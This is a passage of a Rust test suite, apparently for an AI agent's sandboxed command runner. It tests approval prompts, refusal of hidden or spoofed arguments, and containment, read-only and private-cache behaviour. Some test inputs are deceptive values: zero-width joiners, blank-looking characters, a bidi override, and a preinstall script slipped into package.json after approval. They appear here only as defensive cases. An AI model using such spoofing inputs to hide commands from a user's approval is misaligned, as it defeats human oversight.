    std::fs::create_dir_all(w.proj.join("sub")).unwrap();
    symlink(w.proj.join("sub"), w.proj.join("link")).unwrap();
    let sub = format!("{}/sub", w.proj.display());
    for cwd in [sub.as_str(), "sub", "link"] {
        let text = changed_while_asked(&w, &w.proj, cwd, || ()).await;
        assert!(text.contains(&format!("{sub}\n")), "{cwd}: {text}");
    }
}

/// Runs `npm install` for a project whose `package.json` has no scripts, with
/// every run slot taken; `change` is done while the approved call waits.
async fn npm_install_after_a_wait(change: impl FnOnce(&Path)) -> String {
    install_after_a_wait("npm", change).await
}

/// [`npm_install_after_a_wait`] for any package manager.
async fn install_after_a_wait(program: &'static str, change: impl FnOnce(&Path)) -> String {
    let w = runnable(HELPER, RunGate::new(1, Duration::from_secs(30)));
    // A program of the system, which the sandbox rules grant as it is. Linux
    // and macOS both have it at this path.
    symlink("/usr/bin/true", w.base().join("cargo/bin").join(program)).unwrap();
    let manifest = w.proj.join("package.json");
    std::fs::write(&manifest, r#"{"name":"a"}"#).unwrap();
    let held = w
        .host
        .exec
        .gate
        .acquire(StageKey::Pane(PaneId::for_test(2)))
        .await
        .unwrap();
    let asks = Asks::new(Decision::Sent);
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    let running = tokio::spawn(async move { d.call(command(program, &["install"], None)).await });
    while !w.host.exec.gate.is_busy(key()) {
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    change(&manifest);
    drop(held);
    let text = running.await.unwrap().text;
    assert_eq!(asks.asked().len(), 1, "{text}");
    text
}

const PACKAGE_CHANGED: &str = "package.json changed after the question; ask again";

#[tokio::test]
async fn a_package_json_edited_while_waiting_for_a_slot_is_not_run() {
    let text = npm_install_after_a_wait(|manifest| {
        std::fs::write(manifest, r#"{"scripts":{"preinstall":"true"}}"#).unwrap();
    })
    .await;
    assert_eq!(text, PACKAGE_CHANGED);
}

#[tokio::test]
async fn a_package_json_deleted_while_waiting_for_a_slot_is_not_run() {
    let text = npm_install_after_a_wait(|manifest| {
        std::fs::remove_file(manifest).unwrap();
    })
    .await;
    assert_eq!(text, PACKAGE_CHANGED);
}

// The wait is checked for bun as for the others, and for what else decides
// what bun runs.
#[tokio::test]
async fn what_bun_would_run_may_not_change_while_it_waits() {
    type Change = fn(&Path);
    let changes: [Change; 4] = [
        |manifest| std::fs::write(manifest, r#"{"scripts":{"preinstall":"true"}}"#).unwrap(),
        |manifest| std::fs::write(manifest, "{\"name\":\"a\"} // c").unwrap(),
        |manifest| std::fs::write(manifest.with_file_name("binding.gyp"), "{}").unwrap(),
        |manifest| std::fs::write(manifest.with_file_name("pnpm-workspace.yaml"), "").unwrap(),
    ];
    for change in changes {
        assert_eq!(install_after_a_wait("bun", change).await, PACKAGE_CHANGED);
    }
    let text = install_after_a_wait("bun", |_| ()).await;
    assert!(text.starts_with("exit code 0 after "), "{text}");
}

#[tokio::test]
async fn an_untouched_package_json_runs_after_the_wait() {
    let text = npm_install_after_a_wait(|_| ()).await;
    assert!(text.starts_with("exit code 0 after "), "{text}");
}

// A folder the user may enter but not list is a folder all the same: it is
// asked about and the command starts in it.
#[cfg(target_os = "linux")]
#[tokio::test]
async fn a_folder_that_may_not_be_listed_still_runs() {
    use std::os::unix::fs::PermissionsExt;
    let w = runnable(HELPER, gate());
    let (outer, inner) = (w.proj.join("a"), w.proj.join("a/b"));
    std::fs::create_dir_all(&inner).unwrap();
    let mode = |path: &Path, bits| {
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(bits)).unwrap();
    };
    for bits in [0o100, 0o300] {
        mode(&inner, bits);
        mode(&outer, bits);
        let text = changed_while_asked(&w, &w.proj, "a/b", || ()).await;
        mode(&outer, 0o700);
        mode(&inner, 0o700);
        assert!(
            text.contains(&format!("{}\n", inner.display())),
            "{bits:o}: {text}"
        );
    }
}

/// A `run_command` as the engines parse it, with `cwd` as the model wrote it.
fn parsed(cwd: Option<&str>) -> Call {
    let mut args = json!({"program": "cargo", "args": ["test"]});
    if let Some(cwd) = cwd {
        args["cwd"] = Value::from(cwd);
    }
    let none = Default::default();
    crate::core::ai::tools::parse_call_in("run_command", &args, &none, exec_set()).unwrap()
}

// Spec ("Empty cwd"): `""` is the call that leaves `cwd` out, in the record
// of the call, in the question and in where it starts.
#[tokio::test]
async fn an_empty_cwd_is_the_same_call_as_none() {
    assert_eq!(parsed(Some("")), parsed(None));
    assert_ne!(parsed(Some(" ")), parsed(None));
    let w = runnable(HELPER, gate());
    let mut seen = Vec::new();
    for cwd in [None, Some("")] {
        let asks = Asks::new(Decision::Sent);
        let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
        let out = d.call(parsed(cwd)).await;
        assert!(
            out.text.contains(&format!("{}\n", w.proj.display())),
            "{cwd:?}: {}",
            out.text
        );
        seen.push(asks.asked());
    }
    assert_eq!(seen[0], seen[1]);
}

// `--loglevel` takes `--ignore-scripts` as its value and the scripts run.
#[tokio::test]
async fn a_swallowed_ignore_scripts_still_shows_the_scripts() {
    let w = world();
    package(&w, r#"{"postinstall": "a"}"#);
    for flag in ["--loglevel", "--logl"] {
        assert_eq!(
            script_of(&w, "npm", &["ci", flag, "--ignore-scripts"])
                .await
                .as_deref(),
            Some("postinstall: a"),
            "{flag}"
        );
    }
}

// The refusal names the flag, never its value.
#[tokio::test]
async fn a_refused_flag_is_named() {
    let w = world();
    package(&w, r#"{"test": "a"}"#);
    let call = command("npm", &["test", "--cache=AAAAZZZZ"], None);
    assert_eq!(
        refused(&w, call).await,
        (
            "flag not allowed: `--cache` (a flag meant for the script goes after `--`)".into(),
            false
        )
    );
}

// Scripts are shown whole or the run is refused: no `y` on a cut one.
#[tokio::test]
async fn scripts_too_long_to_show_are_refused() {
    const TOO_LONG: &str = "the scripts this would run are too long to show whole (over 2000 characters), so they cannot be approved: ask the user to run it in a terminal";
    let w = world();
    for program in ["npm", "pnpm", "yarn", "bun"] {
        let body = "x".repeat(2100);
        package(&w, &format!(r#"{{"build": "{body}"}}"#));
        let call = command(program, &["run", "build"], None);
        assert_eq!(
            refused(&w, call).await,
            (TOO_LONG.into(), false),
            "{program}"
        );
        // The sum of several counts.
        let half = "x".repeat(1100);
        package(
            &w,
            &format!(r#"{{"prebuild": "{half}", "build": "{half}"}}"#),
        );
        let call = command(program, &["run", "build"], None);
        assert_eq!(
            refused(&w, call).await,
            (TOO_LONG.into(), false),
            "{program}"
        );
    }
    let body = "x".repeat(1900);
    package(&w, &format!(r#"{{"build": "{body}"}}"#));
    assert_eq!(
        script_of(&w, "npm", &["run", "build"]).await,
        Some(format!("build: {body}"))
    );
}

// An emoji keeps its marks; the same marks anywhere else hide in the argument.
#[tokio::test]
async fn an_emoji_argument_is_asked_and_its_marks_alone_are_not() {
    let w = world();
    package(&w, r#"{"test": "a"}"#);
    let marks = [
        "a\u{fe0f}",
        "\u{fe0f}",
        "a\u{200d}b",
        "\u{1f468}\u{200d}",
        "\u{200d}\u{1f468}",
        "\u{2764}\u{fe0f}\u{fe0f}",
        "\u{1f468}\u{200d}\u{200d}\u{1f469}",
    ];
    for arg in marks {
        let call = command("npm", &["test", "--", arg], None);
        assert_eq!(
            refused(&w, call).await,
            ("command cannot be shown safely".into(), false),
            "{arg:?}"
        );
    }
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    let emoji = "\u{2764}\u{fe0f} \u{1f3f3}\u{fe0f}\u{200d}\u{1f308} \u{1f468}\u{200d}\u{1f469}\u{200d}\u{1f467}";
    d.call(command("npm", &["test", "--", emoji], None)).await;
    assert_eq!(asks.asked().len(), 1);
}

// An argument that looks blank cannot be told from a space or nothing.
#[tokio::test]
async fn an_argument_that_looks_blank_is_refused() {
    let w = world();
    package(&w, r#"{"test": "a"}"#);
    for blank in ['\u{3164}', '\u{2800}', '\u{a0}', '\u{3000}'] {
        let arg = format!("a{blank}b");
        let call = command("npm", &["test", "--", &arg], None);
        assert_eq!(
            refused(&w, call).await,
            ("command cannot be shown safely".into(), false),
            "{blank:?}"
        );
    }
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    d.call(command("npm", &["test", "--", "café 日本語 Ω"], None))
        .await;
    assert_eq!(asks.asked().len(), 1);
}

/// Prints the helper options it was given, one line each, then runs the
/// program after `--`.
const ECHO_OPTIONS: &str = "#!/bin/sh\n\
    while [ \"$1\" != \"--\" ]; do printf 'option %s\\n' \"$1\"; shift; done\n\
    shift\n\
    exec \"$@\"\n";

const NO_USERNS: &str = "no user namespace (Operation not permitted)";

#[tokio::test]
async fn where_the_sandbox_cannot_be_set_up_nothing_runs_and_both_are_told() {
    let mut w = runnable(ECHO_OPTIONS, RunGate::default());
    Arc::get_mut(&mut w.host).unwrap().exec.containment =
        Arc::new(|_, _, _, _| Some(Uncontained::Failed("a cover did not go on".to_owned())));
    let asks = Asks::new(Decision::Sent);
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    let out = d.call(command("cargo", &["test"], None)).await;
    assert!(out.is_error, "{}", out.text);
    let said = "the sandbox could not be set up here: a cover did not go on; nothing ran";
    assert!(out.text.contains(said), "{}", out.text);
    assert!(
        out.text.contains("Run the command in a pane"),
        "{}",
        out.text
    );
    assert!(!out.text.contains("option "), "{}", out.text);
    assert!(asks.asked().is_empty());
}

#[tokio::test]
async fn a_command_runs_contained_where_the_system_allows_it() {
    let w = runnable(ECHO_OPTIONS, RunGate::default());
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(
        out.text.contains("option --contain\noption command\n"),
        "{}",
        out.text
    );
    assert!(!out.text.contains("process protection"), "{}", out.text);
}

#[tokio::test]
async fn where_it_does_not_the_command_runs_as_before_and_both_are_told() {
    let mut w = runnable(ECHO_OPTIONS, RunGate::default());
    Arc::get_mut(&mut w.host).unwrap().exec.containment =
        Arc::new(|_, _, _, _| Some(Uncontained::Refused(NO_USERNS.to_owned())));
    let asks = Asks::new(Decision::Sent);
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    let out = d.call(command("cargo", &["test"], None)).await;
    let [ApprovalAsk::Exec { unprotected, .. }] = &asks.asked()[..] else {
        panic!("{:?}", asks.asked());
    };
    let line = unprotected.as_deref().expect("the prompt says it");
    assert!(line.contains(NO_USERNS), "{line}");
    assert!(line.contains("may outlive"), "{line}");
    assert!(line.contains("(Docker, D-Bus) stay reachable"), "{line}");
    assert!(line.contains(".git stays writable"), "{line}");
    assert!(line.contains("caches are shared"), "{line}");
    assert!(!out.is_error, "{}", out.text);
    assert!(!out.text.contains("--contain"), "{}", out.text);
    assert!(out.text.contains(line), "{}", out.text);
}

// A system that really refuses user namespaces, as a stock Ubuntu 24.04 does:
// the real probe and helper must say it refused (never that our setup failed,
// which would stop every command there), and the command runs with the
// protections it has without containment, and says so. Only the CI step that
// has such a system asks for it; it needs the built `lazarobox-shell`.
#[tokio::test]
async fn a_system_that_refuses_user_namespaces_still_runs_the_command() {
    if std::env::var_os("LAZAROBOX_EXPECT_USERNS_REFUSED").is_none_or(|v| v != "1") {
        eprintln!("skipped: LAZAROBOX_EXPECT_USERNS_REFUSED=1 is not set");
        return;
    }
    let tests = std::env::current_exe().unwrap();
    let helper = tests.parent().unwrap().with_file_name("lazarobox-shell");
    assert!(helper.is_file(), "build it first: {helper:?}");
    let said = Arc::new(Mutex::new(Vec::new()));
    let heard = said.clone();
    let mut w = runnable(HELPER, RunGate::default());
    // Granted to `cargo`, and the real helper needs what it grants to exist.
    std::fs::create_dir_all(w.home.join(".rustup")).unwrap();
    let exec = &mut Arc::get_mut(&mut w.host).unwrap().exec;
    exec.helper = Some(helper);
    exec.containment = Arc::new(move |helper, spec, env, cwd| {
        let told = crate::runtime::tools::runner::containment(helper, spec, env, cwd);
        heard.lock().unwrap().push(told.clone());
        told
    });
    let asks = Asks::new(Decision::Sent);
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    let out = d.call(command("cargo", &["test"], None)).await;

    let told = said.lock().unwrap().clone();
    assert!(!told.is_empty(), "the probe did not run");
    for why in &told {
        assert!(matches!(why, Some(Uncontained::Refused(_))), "{why:?}");
    }
    let note = "this system does not allow the extra protections";
    let [ApprovalAsk::Exec { unprotected, .. }] = &asks.asked()[..] else {
        panic!("{:?}", asks.asked());
    };
    let line = unprotected.as_deref().expect("the prompt says it");
    assert!(line.starts_with(note), "{line}");
    assert!(!out.is_error, "{}", out.text);
    assert!(out.text.contains("args: test"), "{}", out.text);
    assert!(out.text.contains(note), "{}", out.text);
}

// The reason may name a folder of the project.
#[tokio::test]
async fn the_reason_of_no_containment_writes_out_what_cannot_be_seen() {
    let mut w = runnable(ECHO_OPTIONS, RunGate::default());
    Arc::get_mut(&mut w.host).unwrap().exec.containment =
        Arc::new(|_, _, _, _| Some(Uncontained::Refused("/w/a\u{202e}b: denied".to_owned())));
    let asks = Asks::new(Decision::Denied("the user declined"));
    let (d, _rx) = w.turn(&w.proj, asks.clone(), exec_set());
    d.call(command("cargo", &["test"], None)).await;
    let [ApprovalAsk::Exec { unprotected, .. }] = &asks.asked()[..] else {
        panic!("{:?}", asks.asked());
    };
    let line = unprotected.as_deref().expect("the prompt says it");
    assert!(
        line.contains("/w/a\u{27e8}U+202E\u{27e9}b: denied"),
        "{line}"
    );
}

#[tokio::test]
async fn protections_that_change_after_the_question_run_nothing() {
    let mut w = runnable(ECHO_OPTIONS, RunGate::default());
    let calls = Arc::new(AtomicU64::new(0));
    Arc::get_mut(&mut w.host).unwrap().exec.containment = Arc::new(move |_, _, _, _| {
        (calls.fetch_add(1, Ordering::SeqCst) > 0)
            .then(|| Uncontained::Refused(NO_USERNS.to_owned()))
    });
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(out.is_error, "{}", out.text);
    assert!(
        out.text.contains("changed after the question"),
        "{}",
        out.text
    );
    assert!(!out.text.contains("option "), "{}", out.text);
}

#[tokio::test]
async fn a_command_runs_with_git_and_lazarobox_s_folder_read_only() {
    let w = runnable(ECHO_OPTIONS, RunGate::default());
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    for folder in [".git", ".lzr"] {
        let lock = format!("option --lock\noption {}\n", w.proj.join(folder).display());
        assert!(out.text.contains(&lock), "{}", out.text);
    }
    // The folder made only to be locked is gone again.
    assert!(!w.proj.join(".lzr").exists());
}

#[tokio::test]
async fn a_git_that_is_a_link_is_said_and_the_command_still_runs_contained() {
    let w = runnable(ECHO_OPTIONS, RunGate::default());
    std::fs::rename(w.proj.join(".git"), w.proj.join("real")).unwrap();
    std::os::unix::fs::symlink("real", w.proj.join(".git")).unwrap();
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    let said = ".git here is not a plain folder";
    assert!(out.text.contains(said), "{}", out.text);
    assert!(out.text.contains("option --contain"), "{}", out.text);
}

#[tokio::test]
async fn a_write_that_the_read_only_places_stopped_is_explained() {
    let failing = "#!/bin/sh\n\
        echo 'error: could not lock config file .git/config: Read-only file system'\n";
    let w = runnable(failing, RunGate::default());
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    let said = "are read-only inside the sandbox";
    assert!(out.text.contains(said), "{}", out.text);
}

#[test]
fn the_project_s_hook_installers_are_named_until_hooks_exist() {
    use crate::runtime::tools::locked::hooks_note;
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path();
    std::fs::create_dir_all(root.join(".git/hooks")).unwrap();
    std::fs::write(root.join(".git/config"), "[core]\n").unwrap();
    std::fs::write(root.join(".git/hooks/pre-commit.sample"), "x").unwrap();
    assert_eq!(hooks_note(root, Program::Cargo), None);
    std::fs::write(root.join("Cargo.lock"), "name = \"cargo-husky\"\n").unwrap();
    let said = hooks_note(root, Program::Cargo).unwrap();
    assert!(said.contains("cargo clean -p cargo-husky"), "{said}");
    for (dependency, command) in [
        ("husky", "npx husky"),
        ("simple-git-hooks", "npx simple-git-hooks"),
        ("lefthook", "npx lefthook install"),
    ] {
        let package = format!("{{\"devDependencies\":{{\"{dependency}\":\"1\"}}}}");
        std::fs::write(root.join("package.json"), package).unwrap();
        let said = hooks_note(root, Program::Npm).unwrap();
        assert!(said.contains(command), "{said}");
    }
    std::fs::write(root.join(".git/hooks/pre-commit"), "x").unwrap();
    assert_eq!(hooks_note(root, Program::Npm), None);
    std::fs::remove_file(root.join(".git/hooks/pre-commit")).unwrap();
    std::fs::write(root.join(".git/config"), "[core]\n\thooksPath = .husky/_\n").unwrap();
    assert_eq!(hooks_note(root, Program::Npm), None);
}

#[tokio::test]
async fn a_translated_read_only_error_is_explained_and_shown_to_the_user() {
    use super::exec::LOCKED_NOTE;
    let Some(said) = crate::runtime::jail::read_only_text("es_ES.UTF-8") else {
        return;
    };
    let failing = format!("#!/bin/sh\necho 'error: {said}'\n");
    let mut w = runnable(&failing, RunGate::default());
    let host = Arc::get_mut(&mut w.host).unwrap();
    let read = host.exec.read.clone();
    host.exec.read = Arc::new(move |name| match name {
        "LANG" => Some(OsString::from("es_ES.UTF-8")),
        other => read(other),
    });
    let (out, events) = w.run(command("cargo", &["test"], None)).await;
    assert!(out.text.contains(LOCKED_NOTE), "{}", out.text);
    let shown = events
        .iter()
        .any(|event| matches!(event, StreamEvent::Notice(line) if line == LOCKED_NOTE));
    assert!(shown, "{events:?}");
}

#[test]
fn the_locked_places_are_the_ones_there_are_when_the_run_starts() {
    use super::exec::fresh_locked;
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    assert_eq!(fresh_locked(None, &root), None);
    let stale = Some(vec![root.join("gone")]);
    std::fs::create_dir(root.join(".git")).unwrap();
    let fresh = fresh_locked(stale, &root).unwrap();
    assert_eq!(fresh, [root.join(".git"), root.join(".lzr")]);
}

#[tokio::test]
async fn a_failure_on_a_hidden_service_is_explained_and_a_success_is_not() {
    use super::exec::SERVICES_NOTE;
    for (status, said) in [
        (
            1,
            "Cannot connect to the Docker daemon at unix:///var/run/docker.sock",
        ),
        (1, "failed to connect to the docker API"),
        (1, "Could not find a valid Docker environment"),
        (1, "dial unix /run/podman/podman.sock: no such file"),
        (1, "connect /run/dbus/system_bus_socket: no such file"),
        (0, "looked for docker.sock"),
    ] {
        let script = format!("#!/bin/sh\necho '{said}'\nexit {status}\n");
        let w = runnable(&script, RunGate::default());
        let (out, events) = w.run(command("cargo", &["test"], None)).await;
        assert_eq!(
            out.text.contains(SERVICES_NOTE),
            status != 0,
            "{}",
            out.text
        );
        let shown = events
            .iter()
            .any(|e| matches!(e, StreamEvent::Notice(line) if line == SERVICES_NOTE));
        assert_eq!(shown, status != 0, "{events:?}");
    }
}

#[tokio::test]
async fn once_a_command_ran_contained_nothing_runs_without() {
    let mut w = runnable(ECHO_OPTIONS, RunGate::default());
    let refuses = Arc::new(AtomicBool::new(false));
    let now = refuses.clone();
    Arc::get_mut(&mut w.host).unwrap().exec.containment = Arc::new(move |_, _, _, _| {
        now.load(Ordering::SeqCst)
            .then(|| Uncontained::Refused(NO_USERNS.to_owned()))
    });
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(!out.is_error, "{}", out.text);
    refuses.store(true, Ordering::SeqCst);
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(out.is_error, "{}", out.text);
    assert!(out.text.contains("nothing ran"), "{}", out.text);
}

#[tokio::test]
async fn the_probe_is_given_what_will_run() {
    let mut w = runnable(ECHO_OPTIONS, RunGate::default());
    let seen = Arc::new(Mutex::new(None));
    let note = seen.clone();
    Arc::get_mut(&mut w.host).unwrap().exec.containment = Arc::new(move |_, spec, _, cwd| {
        *note.lock().unwrap() = Some((spec.clone(), cwd.to_path_buf()));
        None
    });
    w.run(command("cargo", &["test"], None)).await;
    let (spec, cwd) = seen.lock().unwrap().clone().expect("probed");
    assert_eq!(spec.rwx, std::slice::from_ref(&w.proj));
    assert_eq!(cwd, w.proj);
    assert!(
        spec.rx
            .iter()
            .any(|path| path.ends_with("bin") && path != Path::new("/bin"))
    );
    assert!(spec.home.is_some());
}

// The probe passed and the real start did not: nothing ran, and why is shown.
#[tokio::test]
async fn a_start_that_fails_after_the_probe_says_why() {
    let failing = format!(
        "#!/bin/sh\necho 'lazarobox-jail: jail not enforced: setup: a cover (x)' >&{}\nexit 125\n",
        crate::core::ai::jail::STATUS_FD
    );
    let w = runnable(&failing, RunGate::default());
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(out.is_error, "{}", out.text);
    let said = "the Linux sandbox could not be applied: a cover (x)";
    assert!(out.text.contains(said), "{}", out.text);
}

#[tokio::test]
async fn a_cache_is_replaced_by_the_project_s_own_and_its_size_said_twice_at_most() {
    let w = runnable(ECHO_OPTIONS, RunGate::default());
    std::fs::create_dir_all(w.home.join(".npm/_cacache")).unwrap();
    let said = "has its own package caches";
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    let onto = format!(
        "option --cache-onto\noption {}\n",
        w.home.join(".npm").display()
    );
    assert!(out.text.contains(&onto), "{}", out.text);
    let base = w.home.join(".local/share/lazarobox/caches");
    let own = format!("option --cache-from\noption {}/", base.display());
    assert!(out.text.contains(&own), "{}", out.text);
    assert!(!out.text.contains(said), "empty: {}", out.text);

    let folder = std::fs::read_dir(&base)
        .unwrap()
        .next()
        .unwrap()
        .unwrap()
        .path();
    let download = std::fs::File::create(folder.join("download")).unwrap();
    download.set_len(900_000).unwrap();
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(!out.text.contains(said), "under 1 MB: {}", out.text);
    download.set_len(2_000_000).unwrap();
    let (out, events) = w.run(command("cargo", &["test"], None)).await;
    let shown = events
        .iter()
        .any(|event| matches!(event, StreamEvent::Notice(line) if line.contains(said)));
    assert!(shown && out.text.contains(said), "{events:?}");
    assert!(
        out.text.contains("(2 MB, 2 MB for all projects)"),
        "{}",
        out.text
    );
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(!out.text.contains(said), "{}", out.text);
    download.set_len(1_500_000_000).unwrap();
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(out.text.contains("(1500 MB,"), "{}", out.text);
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(!out.text.contains(said), "{}", out.text);
}

#[tokio::test]
async fn caches_that_cannot_be_made_private_run_nothing() {
    use super::exec::NO_CACHES;
    let w = runnable(ECHO_OPTIONS, RunGate::default());
    std::fs::create_dir_all(w.home.join(".npm/_cacache")).unwrap();
    let data = w.home.join(".local/share/lazarobox");
    std::fs::create_dir_all(&data).unwrap();
    std::fs::write(data.join("caches"), "in the way").unwrap();
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(out.is_error && out.text.contains(NO_CACHES), "{}", out.text);
}

// The private folder stands for the whole cache, so nothing is left out of it
// as it is in the user's.
#[tokio::test]
async fn a_private_cache_is_the_whole_cache() {
    let w = runnable(ECHO_OPTIONS, RunGate::default());
    for folder in [
        ".npm/_npx",
        ".local/share/pnpm/store/v11/links",
        "go/pkg/mod/github.com",
    ] {
        std::fs::create_dir_all(w.home.join(folder)).unwrap();
    }
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    for cache in [".npm", ".local/share/pnpm/store", "go/pkg/mod"] {
        let at = w.home.join(cache);
        let onto = format!("option --cache-onto\noption {}\n", at.display());
        assert!(out.text.contains(&onto), "{cache}: {}", out.text);
        let grant = format!("option --rw\noption {}\n", at.display());
        assert!(out.text.contains(&grant), "{cache}: {}", out.text);
    }
}

#[tokio::test]
async fn go_without_caches_of_the_user_gets_folders_it_can_write() {
    let script = "#!/bin/sh\necho \"gocache=$GOCACHE\"\necho \"gomod=$GOMODCACHE\"\n";
    let mut w = runnable(script, RunGate::default());
    // Its own GOROOT, apart from the cargo home.
    let go = w.base().join("go/bin");
    std::fs::create_dir_all(&go).unwrap();
    std::fs::copy(w.base().join("cargo/bin/cargo"), go.join("go")).unwrap();
    let (home, path) = (w.home.clone(), format!("{}:/usr/bin:/bin", go.display()));
    Arc::get_mut(&mut w.host).unwrap().exec.read = Arc::new(move |name| match name {
        "PATH" => Some(OsString::from(&path)),
        "HOME" => Some(home.clone().into()),
        _ => None,
    });
    let (out, _) = w.run(command("go", &["test"], None)).await;
    let ends = |name: &str, folder: &str| {
        let line = out.text.lines().find(|l| l.starts_with(name));
        line.is_some_and(|l| l.ends_with(folder))
    };
    assert!(ends("gocache=", "/go-build"), "{}", out.text);
    assert!(ends("gomod=", "/mod"), "{}", out.text);
}

fn without_namespaces(w: &mut World) {
    Arc::get_mut(&mut w.host).unwrap().exec.containment =
        Arc::new(|_, _, _, _| Some(Uncontained::Refused(NO_USERNS.to_owned())));
}

// npm cannot make its cache in the home: it gets one it can write.
#[tokio::test]
async fn npm_without_a_cache_folder_gets_one_it_can_write() {
    let script = "#!/bin/sh\necho \"cache=$npm_config_cache\"\n";
    for contained in [true, false] {
        let mut w = runnable(script, RunGate::default());
        let bin = w.home.join(".nvm/versions/node/v1/bin");
        std::fs::create_dir_all(&bin).unwrap();
        std::fs::copy(w.base().join("cargo/bin/cargo"), bin.join("npm")).unwrap();
        let (home, path) = (w.home.clone(), format!("{}:/usr/bin:/bin", bin.display()));
        Arc::get_mut(&mut w.host).unwrap().exec.read = Arc::new(move |name| match name {
            "PATH" => Some(OsString::from(&path)),
            "HOME" => Some(home.clone().into()),
            _ => None,
        });
        std::fs::write(w.proj.join("package.json"), "{}").unwrap();
        if !contained {
            without_namespaces(&mut w);
            std::fs::create_dir_all(w.home.join(".npm/_logs")).unwrap();
        }
        let (out, _) = w.run(command("npm", &["test"], None)).await;
        let line = out.text.lines().find(|l| l.starts_with("cache="));
        assert!(line.is_some_and(|l| l.ends_with("/.npm")), "{}", out.text);
    }
}

// Where the caches are shared, a new module host cannot be written: say what to do.
#[tokio::test]
async fn a_go_download_refused_in_the_shared_cache_says_what_to_do() {
    let script = "#!/bin/sh\necho 'mkdir /h/go/pkg/mod/rsc.io: permission denied'\nexit 1\n";
    let mut w = runnable(script, RunGate::default());
    let go = w.base().join("go/bin");
    std::fs::create_dir_all(&go).unwrap();
    std::fs::copy(w.base().join("cargo/bin/cargo"), go.join("go")).unwrap();
    let (home, path) = (w.home.clone(), format!("{}:/usr/bin:/bin", go.display()));
    Arc::get_mut(&mut w.host).unwrap().exec.read = Arc::new(move |name| match name {
        "PATH" => Some(OsString::from(&path)),
        "HOME" => Some(home.clone().into()),
        _ => None,
    });
    without_namespaces(&mut w);
    let (out, _) = w.run(command("go", &["test"], None)).await;
    assert!(out.text.contains("run `go mod download`"), "{}", out.text);
}

// ~/.npm and the Go modules kept elsewhere under another name: no private
// folder can stand for them, so nothing of the user's is granted and the tools
// get the project's own folders.
#[tokio::test]
async fn a_linked_cache_is_never_written_by_a_contained_run() {
    let script = "#!/bin/sh\necho \"cache=$npm_config_cache\"\n";
    let mut w = runnable(script, RunGate::default());
    let bin = w.home.join(".nvm/versions/node/v1/bin");
    std::fs::create_dir_all(&bin).unwrap();
    std::fs::copy(w.base().join("cargo/bin/cargo"), bin.join("npm")).unwrap();
    std::fs::create_dir_all(w.home.join("data/npm/_cacache")).unwrap();
    std::os::unix::fs::symlink("data/npm", w.home.join(".npm")).unwrap();
    std::fs::write(w.proj.join("package.json"), "{}").unwrap();
    let (home, path) = (w.home.clone(), format!("{}:/usr/bin:/bin", bin.display()));
    Arc::get_mut(&mut w.host).unwrap().exec.read = Arc::new(move |name| match name {
        "PATH" => Some(OsString::from(&path)),
        "HOME" => Some(home.clone().into()),
        _ => None,
    });
    let (out, _) = w.run(command("npm", &["test"], None)).await;
    let line = out.text.lines().find(|l| l.starts_with("cache="));
    let base = w.home.join(".local/share/lazarobox/caches");
    let own = format!("cache={}/", base.display());
    assert!(line.is_some_and(|l| l.starts_with(&own)), "{}", out.text);
}

#[tokio::test]
async fn caches_that_cannot_be_made_private_say_why() {
    let w = runnable(ECHO_OPTIONS, RunGate::default());
    std::fs::create_dir(w.home.join(".npm")).unwrap();
    let data = w.home.join(".local/share/lazarobox");
    std::fs::create_dir_all(&data).unwrap();
    std::fs::write(data.join("caches"), "in the way").unwrap();
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    let said = format!("{}: ", super::exec::NO_CACHES);
    assert!(out.text.contains(&said), "{}", out.text);
    let at = data.join("caches");
    assert!(out.text.contains(&at.display().to_string()), "{}", out.text);
}

// A private cache starts empty: an offline or network failure says what to do,
// until the tool's cache holds something.
#[tokio::test]
async fn a_download_that_fails_in_an_empty_private_cache_says_to_run_once_with_network() {
    let script = "#!/bin/sh\necho 'error: failed to download'\nexit 1\n";
    let w = runnable(script, RunGate::default());
    std::fs::create_dir(w.base().join("cargo/registry")).unwrap();
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(out.text.contains("run once with network"), "{}", out.text);
    let base = w.home.join(".local/share/lazarobox/caches");
    let project = std::fs::read_dir(&base)
        .unwrap()
        .next()
        .unwrap()
        .unwrap()
        .path();
    let registry = std::fs::read_dir(&project)
        .unwrap()
        .map(|entry| entry.unwrap().path())
        .find(|path| path.is_dir())
        .unwrap();
    std::fs::create_dir_all(registry.join("cache/index")).unwrap();
    std::fs::write(registry.join("cache/index/a.crate"), "x").unwrap();
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(!out.text.contains("run once with network"), "{}", out.text);
}

#[tokio::test]
async fn any_other_failure_says_nothing_of_the_network() {
    let script = "#!/bin/sh\necho 'test result: FAILED'\nexit 1\n";
    let w = runnable(script, RunGate::default());
    std::fs::create_dir(w.base().join("cargo/registry")).unwrap();
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    assert!(!out.text.contains("run once with network"), "{}", out.text);
}

#[tokio::test]
